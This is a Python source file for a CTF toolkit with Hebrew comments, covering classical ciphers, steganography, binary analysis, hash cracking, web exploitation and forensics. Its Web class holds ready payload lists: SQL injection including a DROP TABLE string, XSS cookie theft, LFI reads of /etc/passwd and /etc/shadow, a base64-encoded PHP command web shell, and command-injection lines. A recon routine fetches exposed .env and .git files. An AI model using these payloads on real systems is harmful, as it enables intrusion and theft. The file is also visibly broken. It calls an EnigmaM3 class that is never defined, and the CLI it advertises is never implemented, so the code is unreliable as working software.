#!/usr/bin/env python3
"""
╔══════════════════════════════════════════════════════════════╗
║                  CTF Toolkit — by rainbowcamel              ║
║  Crypto · Stego · Binary · Web · Hash Cracking · Forensics  ║
╚══════════════════════════════════════════════════════════════╝

Requirements:
    pip install rich requests pillow

Usage (TUI):
    python3 ctf_toolkit.py

Usage (CLI):
    python3 ctf_toolkit.py crypto --mode caesar --text "Hello" --shift 3
    python3 ctf_toolkit.py hash   --crack abc123.txt --hash <hash>
    python3 ctf_toolkit.py stego  --image photo.png --extract
    python3 ctf_toolkit.py binary --file prog.bin --strings
    python3 ctf_toolkit.py web    --url http://target --sqli
    python3 ctf_toolkit.py forensics --file suspicious.pdf
"""

import os
import sys
import base64
import hashlib
import binascii
import argparse
import struct
import re
import string
import itertools
import math
from pathlib import Path
from datetime import datetime

# Rich TUI
from rich.console import Console
from rich.table import Table
from rich.panel import Panel
from rich.prompt import Prompt, Confirm
from rich.rule import Rule
from rich.syntax import Syntax
from rich import box

console = Console()

# ══════════════════════════════════════════════════════
#  UTILITIES
# ══════════════════════════════════════════════════════

def banner():
    console.print(Panel.fit(
        "[bold purple]CTF Toolkit[/bold purple] [dim]by rainbowcamel[/dim]\n\n"
        "[cyan]Crypto[/cyan] · [cyan]Stego[/cyan] · [cyan]Binary[/cyan] · "
        "[cyan]Web[/cyan] · [cyan]Hash[/cyan] · [cyan]Forensics[/cyan]",
        border_style="purple", padding=(1, 4)
    ))

def success(msg): console.print(f"[bold green]✓[/bold green] {msg}")
def error(msg):   console.print(f"[bold red]✗[/bold red] {msg}")
def info(msg):    console.print(f"[bold cyan]→[/bold cyan] {msg}")
def warn(msg):    console.print(f"[bold yellow]⚠[/bold yellow] {msg}")

def print_result(title: str, data: str, lang: str = "text"):
    console.print(Panel(
        Syntax(data, lang, theme="monokai", word_wrap=True),
        title=f"[bold green]{title}[/bold green]",
        border_style="green",
    ))

def save_output(data: str, filename: str = None):
    if filename is None:
        filename = f"ctf_output_{datetime.now().strftime('%H%M%S')}.txt"
    Path(filename).write_text(data, encoding="utf-8")
    success(f"נשמר ב-[bold]{filename}[/bold]")

def read_file(path: str) -> bytes:
    try:
        return Path(path).read_bytes()
    except Exception as e:
        error(f"לא ניתן לקרוא קובץ: {e}")
        return b""

# ══════════════════════════════════════════════════════
#  1. CRYPTO — הצפנה ופענוח
# ══════════════════════════════════════════════════════

class Crypto:
    """כלי הצפנה ופענוח."""

    # ── Caesar ──
    @staticmethod
    def caesar(text: str, shift: int, decode: bool = False) -> str:
        if decode: shift = -shift
        result = []
        for ch in text:
            if ch.isupper():
                result.append(chr((ord(ch) - 65 + shift) % 26 + 65))
            elif ch.islower():
                result.append(chr((ord(ch) - 97 + shift) % 26 + 97))
            else:
                result.append(ch)
        return "".join(result)

    @staticmethod
    def caesar_bruteforce(text: str) -> list[dict]:
        """מנסה את כל 25 המשמרות."""
        return [{"shift": i, "result": Crypto.caesar(text, i, decode=True)} for i in range(1, 26)]

    # ── ROT13 ──
    @staticmethod
    def rot13(text: str) -> str:
        return Crypto.caesar(text, 13)

    # ── XOR ──
    @staticmethod
    def xor(data: bytes, key: bytes) -> bytes:
        return bytes(b ^ key[i % len(key)] for i, b in enumerate(data))

    @staticmethod
    def xor_bruteforce(data: bytes, max_keylen: int = 4) -> list[dict]:
        """מנסה מפתחות XOR חד-בייטיים."""
        results = []
        for k in range(1, 256):
            dec = Crypto.xor(data, bytes([k]))
            try:
                txt = dec.decode("utf-8", errors="ignore")
                printable = sum(c in string.printable for c in txt)
                score = printable / len(txt) if txt else 0
                if score > 0.85:
                    results.append({"key": k, "hex_key": hex(k), "result": txt, "score": round(score, 3)})
            except Exception:
                pass
        return sorted(results, key=lambda x: -x["score"])[:10]

    # ── Base64 / Base32 / Base16 ──
    @staticmethod
    def base_encode(data: str, base: int = 64) -> str:
        b = data.encode()
        if base == 64:  return base64.b64encode(b).decode()
        if base == 32:  return base64.b32encode(b).decode()
        if base == 16:  return base64.b16encode(b).decode()
        return ""

    @staticmethod
    def base_decode(data: str, base: int = 64) -> str:
        try:
            if base == 64:  return base64.b64decode(data + "==").decode(errors="replace")
            if base == 32:  return base64.b32decode(data + "=" * ((8 - len(data) % 8) % 8)).decode(errors="replace")
            if base == 16:  return base64.b16decode(data).decode(errors="replace")
        except Exception as e:
            return f"[שגיאה: {e}]"
        return ""

    @staticmethod
    def base_autodetect(data: str) -> dict:
        """מנסה לפענח אוטומטית ב-Base64/32/16."""
        results = {}
        for b in [64, 32, 16]:
            r = Crypto.base_decode(data.strip(), b)
            if r and "[שגיאה" not in r:
                results[f"Base{b}"] = r
        return results

    # ── Vigenère ──
    @staticmethod
    def vigenere(text: str, key: str, decode: bool = False) -> str:
        key = key.lower()
        result, ki = [], 0
        for ch in text:
            if ch.isalpha():
                shift = ord(key[ki % len(key)]) - ord("a")
                if decode: shift = -shift
                base = ord("A") if ch.isupper() else ord("a")
                result.append(chr((ord(ch) - base + shift) % 26 + base))
                ki += 1
            else:
                result.append(ch)
        return "".join(result)

    # ── Atbash ──
    @staticmethod
    def atbash(text: str) -> str:
        result = []
        for ch in text:
            if ch.isupper(): result.append(chr(90 - (ord(ch) - 65)))
            elif ch.islower(): result.append(chr(122 - (ord(ch) - 97)))
            else: result.append(ch)
        return "".join(result)

    # ── Morse ──
    MORSE = {
        'A':'.-','B':'-...','C':'-.-.','D':'-..','E':'.','F':'..-.','G':'--.','H':'....','I':'..','J':'.---',
        'K':'-.-','L':'.-..','M':'--','N':'-.','O':'---','P':'.--.','Q':'--.-','R':'.-.','S':'...','T':'-',
        'U':'..-','V':'...-','W':'.--','X':'-..-','Y':'-.--','Z':'--..',
        '0':'-----','1':'.----','2':'..---','3':'...--','4':'....-','5':'.....',
        '6':'-....','7':'--...','8':'---..','9':'----.',
        '.':'.-.-.-',',':'--..--','?':'..--..','!':'-.-.--',' ':'/'
    }
    MORSE_REV = {v: k for k, v in MORSE.items()}

    @staticmethod
    def morse_encode(text: str) -> str:
        return " ".join(Crypto.MORSE.get(c.upper(), "?") for c in text)

    @staticmethod
    def morse_decode(code: str) -> str:
        return "".join(Crypto.MORSE_REV.get(w, "?") for w in code.split())

    # ── Hex ──
    @staticmethod
    def to_hex(text: str) -> str:
        return text.encode().hex()

    @staticmethod
    def from_hex(h: str) -> str:
        try: return bytes.fromhex(h.replace(" ", "")).decode(errors="replace")
        except: return "[שגיאה]"

    # ── Binary ──
    @staticmethod
    def to_binary(text: str) -> str:
        return " ".join(format(ord(c), "08b") for c in text)

    @staticmethod
    def from_binary(b: str) -> str:
        try:
            bits = b.replace(" ", "")
            return "".join(chr(int(bits[i:i+8], 2)) for i in range(0, len(bits), 8))
        except: return "[שגיאה]"

    # ── URL Encode ──
    @staticmethod
    def url_encode(text: str) -> str:
        from urllib.parse import quote
        return quote(text)

    @staticmethod
    def url_decode(text: str) -> str:
        from urllib.parse import unquote
        return unquote(text)


# ══════════════════════════════════════════════════════
#  2. STEGANOGRAPHY
# ══════════════════════════════════════════════════════

class Stego:
    """כלי Steganography."""

    @staticmethod
    def extract_strings(data: bytes, min_len: int = 4) -> list[str]:
        """מחלץ מחרוזות קריאות מנתונים בינאריים."""
        pattern = rb"[ -~]{" + str(min_len).encode() + rb",}"
        return [m.decode(errors="ignore") for m in re.findall(pattern, data)]

    @staticmethod
    def lsb_extract_image(path: str) -> str:
        """מחלץ ביטים נמוכים מתמונה (LSB Steganography)."""
        try:
            from PIL import Image
            img = Image.open(path).convert("RGB")
            bits = []
            for y in range(img.height):
                for x in range(img.width):
                    r, g, b = img.getpixel((x, y))
                    bits.extend([r & 1, g & 1, b & 1])

            chars = []
            for i in range(0, len(bits) - 7, 8):
                byte = 0
                for j in range(8):
                    byte = (byte << 1) | bits[i + j]
                if byte == 0:
                    break
                chars.append(chr(byte))
            return "".join(chars)
        except ImportError:
            return "[Pillow לא מותקן — pip install pillow]"
        except Exception as e:
            return f"[שגיאה: {e}]"

    @staticmethod
    def lsb_hide_image(path: str, message: str, output: str = "output.png"):
        """מסתיר הודעה בתמונה עם LSB."""
        try:
            from PIL import Image
            img = Image.open(path).convert("RGB")
            msg_bits = "".join(format(ord(c), "08b") for c in message + "\x00")
            pixels = list(img.getdata())
            new_pixels = []
            bi = 0
            for r, g, b in pixels:
                if bi < len(msg_bits):
                    r = (r & ~1) | int(msg_bits[bi]); bi += 1
                if bi < len(msg_bits):
                    g = (g & ~1) | int(msg_bits[bi]); bi += 1
                if bi < len(msg_bits):
                    b = (b & ~1) | int(msg_bits[bi]); bi += 1
                new_pixels.append((r, g, b))
            out = Image.new("RGB", img.size)
            out.putdata(new_pixels)
            out.save(output)
            return output
        except ImportError:
            return "[Pillow לא מותקן]"
        except Exception as e:
            return f"[שגיאה: {e}]"

    @staticmethod
    def metadata(path: str) -> dict:
        """שולף metadata מקובץ."""
        info = {"size": os.path.getsize(path), "modified": datetime.fromtimestamp(os.path.getmtime(path)).isoformat()}
        try:
            from PIL import Image
            from PIL.ExifTags import TAGS
            img = Image.open(path)
            info["format"] = img.format
            info["mode"] = img.mode
            info["dimensions"] = f"{img.width}x{img.height}"
            exif = img._getexif()
            if exif:
                for tag_id, val in exif.items():
                    tag = TAGS.get(tag_id, tag_id)
                    info[f"exif_{tag}"] = str(val)
        except Exception:
            pass
        return info

    @staticmethod
    def check_magic_bytes(data: bytes) -> str:
        """מזהה סוג קובץ לפי magic bytes."""
        MAGIC = {
            b"\xff\xd8\xff":        "JPEG",
            b"\x89PNG\r\n\x1a\n":  "PNG",
            b"GIF8":                "GIF",
            b"BM":                  "BMP",
            b"PK\x03\x04":         "ZIP",
            b"Rar!":                "RAR",
            b"\x1f\x8b":           "GZIP",
            b"%PDF":                "PDF",
            b"\x7fELF":            "ELF (Linux binary)",
            b"MZ":                  "PE (Windows binary)",
            b"RIFF":                "WAV/AVI",
            b"ftyp":                "MP4",
            b"\x00\x00\x00\x0cftyp": "MP4",
            b"OggS":                "OGG",
            b"ID3":                 "MP3",
            b"\xff\xfb":           "MP3",
            b"SQLite":              "SQLite DB",
            b"\xca\xfe\xba\xbe":   "Java Class",
        }
        for magic, ftype in MAGIC.items():
            if data[:len(magic)] == magic:
                return ftype
        # Check for text
        try:
            data[:512].decode("utf-8")
            return "Text / Script"
        except Exception:
            pass
        return "Unknown"


# ══════════════════════════════════════════════════════
#  3. BINARY / REVERSE ENGINEERING
# ══════════════════════════════════════════════════════

class Binary:
    """כלי ניתוח בינארי."""

    @staticmethod
    def hexdump(data: bytes, width: int = 16) -> str:
        lines = []
        for i in range(0, len(data), width):
            chunk = data[i:i+width]
            hex_part = " ".join(f"{b:02x}" for b in chunk)
            ascii_part = "".join(chr(b) if 32 <= b < 127 else "." for b in chunk)
            lines.append(f"{i:08x}  {hex_part:<{width*3}}  |{ascii_part}|")
        return "\n".join(lines)

    @staticmethod
    def strings(data: bytes, min_len: int = 4) -> list[str]:
        """מחלץ מחרוזות ASCII."""
        pattern = rb"[ -~]{" + str(min_len).encode() + rb",}"
        return [m.decode() for m in re.findall(pattern, data)]

    @staticmethod
    def find_flags(data: bytes | str, prefix: str = "CTF{") -> list[str]:
        """מחפש flags נפוצים (CTF{...}, flag{...}, HTB{...})."""
        if isinstance(data, bytes):
            text = data.decode(errors="ignore")
        else:
            text = data
        patterns = [
            r"CTF\{[^}]+\}",
            r"flag\{[^}]+\}",
            r"FLAG\{[^}]+\}",
            r"HTB\{[^}]+\}",
            r"picoCTF\{[^}]+\}",
            r"DUCTF\{[^}]+\}",
            rf"{re.escape(prefix)}[^}}]+\}}",
        ]
        flags = []
        for p in patterns:
            flags.extend(re.findall(p, text, re.IGNORECASE))
        return list(set(flags))

    @staticmethod
    def entropy(data: bytes) -> float:
        """מחשב Shannon entropy — גבוה = מוצפן/דחוס."""
        if not data: return 0.0
        freq = [0] * 256
        for b in data: freq[b] += 1
        h = 0.0
        for f in freq:
            if f > 0:
                p = f / len(data)
                h -= p * math.log2(p)
        return round(h, 4)

    @staticmethod
    def find_embedded_files(data: bytes) -> list[dict]:
        """מחפש קבצים מוטמעים לפי magic bytes."""
        SIGNATURES = {
            b"\xff\xd8\xff":        ("JPEG", ".jpg"),
            b"\x89PNG\r\n\x1a\n":  ("PNG",  ".png"),
            b"PK\x03\x04":         ("ZIP",  ".zip"),
            b"%PDF":                ("PDF",  ".pdf"),
            b"\x7fELF":            ("ELF",  ".elf"),
            b"GIF8":                ("GIF",  ".gif"),
        }
        found = []
        for sig, (ftype, ext) in SIGNATURES.items():
            offset = 0
            while True:
                idx = data.find(sig, offset)
                if idx == -1: break
                found.append({"type": ftype, "ext": ext, "offset": hex(idx), "offset_dec": idx})
                offset = idx + 1
        return found

    @staticmethod
    def disassemble_hint(data: bytes) -> str:
        """רמזים בסיסיים על ארכיטקטורה ללא capstone."""
        hints = []
        if data[:4] == b"\x7fELF":
            ei_class = data[4]
            ei_data  = data[5]
            e_machine = struct.unpack_from("<H", data, 18)[0] if len(data) > 20 else 0
            hints.append(f"ELF {'64-bit' if ei_class == 2 else '32-bit'}")
            hints.append(f"Endianness: {'Little' if ei_data == 1 else 'Big'}")
            MACHINES = {0x3e: "x86-64", 0x28: "ARM", 0xb7: "AArch64", 0x08: "MIPS", 0x02: "SPARC"}
            hints.append(f"Architecture: {MACHINES.get(e_machine, hex(e_machine))}")
        elif data[:2] == b"MZ":
            hints.append("PE (Windows Executable)")
            if b"This program cannot be run in DOS mode" in data[:512]:
                hints.append("Standard PE header detected")
        else:
            hints.append(f"Magic: {data[:8].hex()}")
        return "\n".join(hints)

    @staticmethod
    def patch_bytes(data: bytes, offset: int, new_bytes: bytes) -> bytes:
        """מחליף בתים בקובץ בינארי."""
        return data[:offset] + new_bytes + data[offset + len(new_bytes):]


# ══════════════════════════════════════════════════════
#  4. HASH CRACKING
# ══════════════════════════════════════════════════════

class HashCrack:
    """כלי בדיקת hash."""

    ALGOS = {
        32:  ["md5"],
        40:  ["sha1"],
        56:  ["sha224"],
        64:  ["sha256"],
        96:  ["sha384"],
        128: ["sha512"],
    }

    @staticmethod
    def identify(h: str) -> list[str]:
        """מזהה אלגוריתם לפי אורך."""
        h = h.strip()
        algos = HashCrack.ALGOS.get(len(h), [])
        # בדיקות נוספות
        if h.startswith("$2b$") or h.startswith("$2a$"): algos = ["bcrypt"]
        if h.startswith("$6$"): algos = ["sha512crypt"]
        if h.startswith("$1$"): algos = ["md5crypt"]
        if not algos: algos = ["unknown"]
        return algos

    @staticmethod
    def crack_wordlist(target_hash: str, wordlist_path: str,
                       algo: str = "md5", callback=None) -> str | None:
        """פענוח hash מול wordlist."""
        try:
            with open(wordlist_path, "r", encoding="utf-8", errors="ignore") as f:
                for i, line in enumerate(f):
                    word = line.strip()
                    h = hashlib.new(algo, word.encode()).hexdigest()
                    if h == target_hash:
                        return word
                    if callback and i % 10000 == 0:
                        callback(i, word)
        except FileNotFoundError:
            error(f"Wordlist לא נמצאה: {wordlist_path}")
        return None

    @staticmethod
    def crack_common(target_hash: str, algo: str = "md5") -> str | None:
        """בדיקת סיסמאות נפוצות מאוד."""
        COMMON = [
            "password","123456","admin","root","toor","test","flag","letmein",
            "qwerty","abc123","password1","12345678","monkey","dragon","master",
            "login","welcome","hello","shadow","sunshine","princess","iloveyou",
            "rockyou","batman","superman","secret","pass","1234","0000","1111",
            "password123","admin123","root123","test123","user","guest","default",
            "changeme","letmein1","baseball","football","soccer","hockey",
        ]
        for word in COMMON:
            for variant in [word, word.capitalize(), word.upper(), word + "1", word + "!"]:
                h = hashlib.new(algo, variant.encode()).hexdigest()
                if h == target_hash:
                    return variant
        return None

    @staticmethod
    def hash_text(text: str) -> dict:
        """מייצר hash של טקסט בכל האלגוריתמים הנפוצים."""
        b = text.encode()
        return {
            "MD5":    hashlib.md5(b).hexdigest(),
            "SHA1":   hashlib.sha1(b).hexdigest(),
            "SHA224": hashlib.sha224(b).hexdigest(),
            "SHA256": hashlib.sha256(b).hexdigest(),
            "SHA384": hashlib.sha384(b).hexdigest(),
            "SHA512": hashlib.sha512(b).hexdigest(),
        }

    @staticmethod
    def crack_bruteforce(target_hash: str, algo: str = "md5",
                         charset: str = string.ascii_lowercase + string.digits,
                         max_len: int = 5) -> str | None:
        """Brute-force עד אורך מקסימלי."""
        for length in range(1, max_len + 1):
            for combo in itertools.product(charset, repeat=length):
                word = "".join(combo)
                if hashlib.new(algo, word.encode()).hexdigest() == target_hash:
                    return word
        return None


# ══════════════════════════════════════════════════════
#  5. WEB EXPLOITATION
# ══════════════════════════════════════════════════════

class Web:
    """כלי Web exploitation."""

    SQLI_PAYLOADS = [
        "' OR '1'='1", "' OR '1'='1'--", "' OR 1=1--", "admin'--",
        "' OR 1=1#", "') OR ('1'='1", "1' ORDER BY 1--",
        "1' UNION SELECT NULL--", "1' UNION SELECT NULL,NULL--",
        "1' AND SLEEP(5)--", "1'; DROP TABLE users--",
        "' OR 'x'='x", "\" OR \"1\"=\"1", "' OR ''='",
    ]

    XSS_PAYLOADS = [
        "<script>alert('XSS')</script>",
        "<img src=x onerror=alert('XSS')>",
        "<svg onload=alert('XSS')>",
        "javascript:alert('XSS')",
        "'><script>alert(document.cookie)</script>",
        "<body onload=alert('XSS')>",
        "{{7*7}}",  # SSTI
        "${7*7}",   # SSTI
        "<iframe src=\"javascript:alert('XSS')\">",
        "';alert('XSS')//",
    ]

    LFI_PAYLOADS = [
        "../../../../etc/passwd",
        "../../../../etc/shadow",
        "../../../../windows/win.ini",
        "php://filter/convert.base64-encode/resource=index.php",
        "php://input",
        "data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7Pz4=",
        "....//....//....//etc/passwd",
        "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
    ]

    CMD_PAYLOADS = [
        "; ls -la", "| ls -la", "& dir", "`id`",
        "$(id)", "; cat /etc/passwd", "; id",
        "%0als", "\nid", ";ping -c 1 127.0.0.1",
    ]

    @staticmethod
    def analyze_headers(url: str) -> dict:
        """בודק headers אבטחה של אתר."""
        try:
            import requests
            resp = requests.get(url, timeout=5, allow_redirects=True)
            SECURITY_HEADERS = [
                "Content-Security-Policy", "X-Frame-Options",
                "X-XSS-Protection", "Strict-Transport-Security",
                "X-Content-Type-Options", "Referrer-Policy",
                "Permissions-Policy", "Server", "X-Powered-By",
            ]
            found = {}
            missing = []
            for h in SECURITY_HEADERS:
                val = resp.headers.get(h)
                if val:
                    found[h] = val
                elif h not in ("Server", "X-Powered-By"):
                    missing.append(h)
            return {
                "status": resp.status_code,
                "found_headers": found,
                "missing_security_headers": missing,
                "cookies": dict(resp.cookies),
                "redirect_chain": [r.url for r in resp.history],
            }
        except ImportError:
            return {"error": "pip install requests"}
        except Exception as e:
            return {"error": str(e)}

    @staticmethod
    def robots_sitemap(url: str) -> dict:
        """בודק robots.txt ו-sitemap.xml."""
        try:
            import requests
            base = url.rstrip("/")
            results = {}
            for path in ["/robots.txt", "/sitemap.xml", "/.git/HEAD",
                         "/.env", "/admin", "/wp-admin", "/phpmyadmin"]:
                try:
                    r = requests.get(base + path, timeout=3)
                    results[path] = {"status": r.status_code, "size": len(r.content)}
                    if r.status_code == 200 and path in ("/robots.txt", "/.env", "/.git/HEAD"):
                        results[path]["content"] = r.text[:500]
                except Exception:
                    pass
            return results
        except ImportError:
            return {"error": "pip install requests"}

    @staticmethod
    def decode_jwt(token: str) -> dict:
        """מפענח JWT token (ללא אימות חתימה)."""
        try:
            parts = token.split(".")
            if len(parts) != 3:
                return {"error": "לא JWT תקין"}
            def decode_part(p):
                p += "=" * (4 - len(p) % 4)
                return base64.urlsafe_b64decode(p).decode(errors="replace")
            import json
            return {
                "header":  json.loads(decode_part(parts[0])),
                "payload": json.loads(decode_part(parts[1])),
                "signature": parts[2][:20] + "...",
            }
        except Exception as e:
            return {"error": str(e)}

    @staticmethod
    def generate_wordlist(base: str) -> list[str]:
        """מייצר wordlist מבוסס על מילה בסיסית."""
        variants = [base, base.lower(), base.upper(), base.capitalize()]
        for sep in ["", "_", "-", ".", "@"]:
            for num in ["", "1", "123", "2024", "2025", "!"]:
                variants.append(f"{base}{sep}{num}")
                variants.append(f"{num}{sep}{base}")
        return list(set(variants))


# ══════════════════════════════════════════════════════
#  6. FORENSICS
# ══════════════════════════════════════════════════════

class Forensics:
    """כלי Forensics."""

    @staticmethod
    def file_info(path: str) -> dict:
        """מידע מלא על קובץ."""
        data = read_file(path)
        if not data:
            return {}
        return {
            "path":       path,
            "size":       f"{len(data):,} bytes",
            "type":       Stego.check_magic_bytes(data),
            "magic_hex":  data[:8].hex(),
            "md5":        hashlib.md5(data).hexdigest(),
            "sha256":     hashlib.sha256(data).hexdigest(),
            "entropy":    Binary.entropy(data),
            "strings":    len(Binary.strings(data)),
            "flags":      Binary.find_flags(data),
            "embedded":   Binary.find_embedded_files(data),
        }

    @staticmethod
    def extract_all_strings(path: str, min_len: int = 6) -> list[str]:
        data = read_file(path)
        return Binary.strings(data, min_len) if data else []

    @staticmethod
    def carve_files(path: str, output_dir: str = "carved"):
        """מחלץ קבצים מוטמעים."""
        data = read_file(path)
        if not data: return
        found = Binary.find_embedded_files(data)
        if not found:
            info("לא נמצאו קבצים מוטמעים")
            return
        os.makedirs(output_dir, exist_ok=True)
        for i, f in enumerate(found):
            offset = f["offset_dec"]
            chunk = data[offset:offset + 1024 * 1024]  # עד 1MB
            out_path = f"{output_dir}/carved_{i:03d}{f['ext']}"
            Path(out_path).write_bytes(chunk)
            success(f"חולץ {f['type']} → {out_path}")

    @staticmethod
    def timeline(path: str) -> dict:
        """מידע זמן על קובץ."""
        s = os.stat(path)
        return {
            "created":  datetime.fromtimestamp(s.st_ctime).isoformat(),
            "modified": datetime.fromtimestamp(s.st_mtime).isoformat(),
            "accessed": datetime.fromtimestamp(s.st_atime).isoformat(),
        }

    @staticmethod
    def find_urls(data: bytes) -> list[str]:
        text = data.decode(errors="ignore")
        return re.findall(r"https?://[^\s\"'<>]+", text)

    @staticmethod
    def find_emails(data: bytes) -> list[str]:
        text = data.decode(errors="ignore")
        return list(set(re.findall(r"[a-zA-Z0-9._%+\-]+@[a-zA-Z0-9.\-]+\.[a-zA-Z]{2,}", text)))

    @staticmethod
    def find_ips(data: bytes) -> list[str]:
        text = data.decode(errors="ignore")
        return list(set(re.findall(r"\b(?:\d{1,3}\.){3}\d{1,3}\b", text)))

    @staticmethod
    def find_keys(data: bytes) -> list[str]:
        text = data.decode(errors="ignore")
        patterns = [
            r"-----BEGIN (?:RSA |EC |DSA |OPENSSH )?PRIVATE KEY-----.*?-----END (?:RSA |EC |DSA |OPENSSH )?PRIVATE KEY-----",
            r"-----BEGIN CERTIFICATE-----.*?-----END CERTIFICATE-----",
            r"[A-Za-z0-9+/]{40,}={0,2}",  # potential base64 keys
        ]
        found = []
        for p in patterns:
            found.extend(re.findall(p, text, re.DOTALL))
        return found[:5]


# ══════════════════════════════════════════════════════
#  TUI — ממשק אינטראקטיבי
# ══════════════════════════════════════════════════════

def tui_crypto():
    console.print(Rule("[bold cyan]🔐 Crypto & Encoding[/bold cyan]", style="cyan"))
    modes = Table(box=box.SIMPLE, show_header=False, padding=(0,2))
    modes.add_column("", style="bold purple", width=4)
    modes.add_column("", style="white", width=20)
    modes.add_column("", style="dim")
    modes.add_row("1",  "Caesar / ROT13",    "הצפנה בהזזה")
    modes.add_row("2",  "XOR",               "הצפנת XOR + Brute-Force")
    modes.add_row("3",  "Base64/32/16",      "קידוד / פענוח")
    modes.add_row("4",  "Vigenère",          "צופן Vigenère")
    modes.add_row("5",  "Atbash",            "צופן מראה")
    modes.add_row("6",  "Morse",             "קוד מורס")
    modes.add_row("7",  "Hex",               "Hex encode/decode")
    modes.add_row("8",  "Binary",            "Binary encode/decode")
    modes.add_row("9",  "URL Encode",        "URL encode/decode")
    modes.add_row("10", "Auto-detect",       "ניסיון פענוח אוטומטי")
    modes.add_row("11", "Enigma M3",          "מכונת Enigma WWII — הצפנה/פענוח/Brute")
    console.print(modes)

    choice = Prompt.ask("[purple]בחר[/purple]", choices=[str(i) for i in range(1,12)], default="1")
    text = Prompt.ask("[cyan]טקסט / נתונים[/cyan]")

    if choice == "1":
        mode = Prompt.ask("encode/decode/bruteforce", choices=["encode","decode","bruteforce"], default="decode")
        if mode == "bruteforce":
            results = Crypto.caesar_bruteforce(text)
            t = Table(box=box.SIMPLE, border_style="green")
            t.add_column("Shift", style="cyan", width=7)
            t.add_column("תוצאה", style="white")
            for r in results:
                t.add_row(str(r["shift"]), r["result"])
            console.print(t)
        else:
            shift = int(Prompt.ask("shift", default="13"))
            result = Crypto.caesar(text, shift, mode == "decode")
            print_result(f"Caesar (shift={shift})", result)

    elif choice == "2":
        mode = Prompt.ask("encode/decode/bruteforce", choices=["encode","decode","bruteforce"], default="bruteforce")
        data = text.encode()
        if mode == "bruteforce":
            results = Crypto.xor_bruteforce(data)
            if not results:
                warn("לא נמצאו תוצאות טובות")
            else:
                t = Table(box=box.SIMPLE, border_style="green")
                t.add_column("Key", style="cyan", width=8)
                t.add_column("Score", style="yellow", width=8)
                t.add_column("תוצאה", style="white")
                for r in results[:8]:
                    t.add_row(r["hex_key"], str(r["score"]), r["result"][:60])
                console.print(t)
        else:
            key = Prompt.ask("מפתח (hex, לדוגמה: 0x41)")
            key_b = bytes.fromhex(key.replace("0x","").replace(" ",""))
            result = Crypto.xor(data, key_b)
            print_result("XOR", result.decode(errors="replace"))

    elif choice == "3":
        base = int(Prompt.ask("Base", choices=["64","32","16"], default="64"))
        mode = Prompt.ask("encode/decode", choices=["encode","decode"], default="decode")
        if mode == "encode":
            print_result(f"Base{base} Encode", Crypto.base_encode(text, base))
        else:
            print_result(f"Base{base} Decode", Crypto.base_decode(text, base))

    elif choice == "4":
        key = Prompt.ask("מפתח")
        mode = Prompt.ask("encode/decode", choices=["encode","decode"], default="decode")
        print_result("Vigenère", Crypto.vigenere(text, key, mode == "decode"))

    elif choice == "5":
        print_result("Atbash", Crypto.atbash(text))

    elif choice == "6":
        mode = Prompt.ask("encode/decode", choices=["encode","decode"], default="decode")
        if mode == "encode":
            print_result("Morse Encode", Crypto.morse_encode(text))
        else:
            print_result("Morse Decode", Crypto.morse_decode(text))

    elif choice == "7":
        mode = Prompt.ask("encode/decode", choices=["encode","decode"], default="decode")
        if mode == "encode":
            print_result("Hex", Crypto.to_hex(text))
        else:
            print_result("Hex Decode", Crypto.from_hex(text))

    elif choice == "8":
        mode = Prompt.ask("encode/decode", choices=["encode","decode"], default="decode")
        if mode == "encode":
            print_result("Binary", Crypto.to_binary(text))
        else:
            print_result("Binary Decode", Crypto.from_binary(text))

    elif choice == "9":
        mode = Prompt.ask("encode/decode", choices=["encode","decode"], default="decode")
        if mode == "encode":
            print_result("URL Encode", Crypto.url_encode(text))
        else:
            print_result("URL Decode", Crypto.url_decode(text))

    elif choice == "11":
        console.print(Rule("[bold]🎰 Enigma M3[/bold]", style="purple"))
        cfg = EnigmaM3.available_configs()
        info(f"Rotors זמינים: {', '.join(cfg['rotors'])}")
        info(f"Reflectors: {', '.join(cfg['reflectors'])}")
        console.print()

        mode = Prompt.ask("מצב", choices=["encrypt","decrypt","bruteforce"], default="decrypt")

        if mode in ("encrypt", "decrypt"):
            r1 = Prompt.ask("Rotor שמאלי",   choices=cfg["rotors"], default="I")
            r2 = Prompt.ask("Rotor מרכזי",   choices=cfg["rotors"], default="II")
            r3 = Prompt.ask("Rotor ימני",    choices=cfg["rotors"], default="III")
            ref = Prompt.ask("Reflector",    choices=cfg["reflectors"], default="UKW-B")
            pos = Prompt.ask("מיקומים התחלתיים (3 אותיות)", default="AAA").upper()[:3]
            rng = Prompt.ask("Ring settings (3 אותיות)",    default="AAA").upper()[:3]
            pb  = Prompt.ask("Plugboard (לדוגמה: AZ BX, או ריק)", default="")
            txt = Prompt.ask("טקסט")
            machine = EnigmaM3((r1, r2, r3), ref, pos, rng, pb)
            result  = machine.process(txt)
            print_result(f"Enigma M3 {'Encrypted' if mode=='encrypt' else 'Decrypted'}", result)

        elif mode == "bruteforce":
            warn("Brute-force על כל 17,576 מיקומי התחלה — עשוי לקחת כ-30 שניות")
            r1  = Prompt.ask("Rotor שמאלי",  choices=cfg["rotors"], default="I")
            r2  = Prompt.ask("Rotor מרכזי",  choices=cfg["rotors"], default="II")
            r3  = Prompt.ask("Rotor ימני",   choices=cfg["rotors"], default="III")
            ref = Prompt.ask("Reflector",   choices=cfg["reflectors"], default="UKW-B")
            rng = Prompt.ask("Ring settings", default="AAA")
            pb  = Prompt.ask("Plugboard",   default="")
            ciphertext = Prompt.ask("Ciphertext")
            crib = Prompt.ask("Crib (מילה ידועה בplaintext)", default="THE")
            with console.status(f"[red]מנסה 17,576 מיקומים עם crib '{crib}'...[/red]"):
                hits = EnigmaM3.bruteforce_positions(
                    ciphertext, (r1,r2,r3), ref, rng, pb, crib
                )
            if not hits:
                warn(f"לא נמצאו מיקומים עם crib '{crib}'. נסה crib אחר.")
            else:
                t = Table(title=f"[green]✓ {len(hits)} מיקומים נמצאו[/green]",
                          box=box.ROUNDED, border_style="green", show_lines=True)
                t.add_column("מיקום", style="cyan", width=10)
                t.add_column("Plaintext", style="white")
                for h in hits[:20]:
                    t.add_row(h["positions"], h["plaintext"])
                console.print(t)

    elif choice == "10":
        info("מנסה פענוח אוטומטי...")
        # Base autodetect
        b = Crypto.base_autodetect(text)
        if b:
            for k, v in b.items():
                print_result(f"Auto → {k}", v)
        # ROT13
        rot = Crypto.rot13(text)
        if rot != text:
            print_result("ROT13", rot)
        # Caesar bruteforce
        results = Crypto.caesar_bruteforce(text)
        info(f"Caesar brute: {results[0]['result']} (shift=1) ... {results[12]['result']} (shift=13)")


